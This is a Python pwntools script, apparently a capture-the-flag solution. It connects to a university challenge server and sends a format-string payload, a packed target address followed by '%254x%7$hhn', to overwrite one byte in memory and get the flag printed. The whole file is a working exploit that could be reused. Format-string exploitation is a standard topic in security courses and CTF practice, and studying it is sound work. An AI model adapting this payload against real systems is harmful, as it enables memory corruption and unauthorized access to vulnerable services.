from pwn import *

def main():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25195
    p = remote(host, port)

    # 2. Setup the address
    target_addr = 0x804c044
    msb_addr = target_addr + 3  # This is 0x804c047

    # padding = (255 + 3) - 4 = 254

    # 3. Construct the Payload
    payload = p32(msb_addr) + b"%254x" + b"%7$hhn"

    # 4. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 6. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()
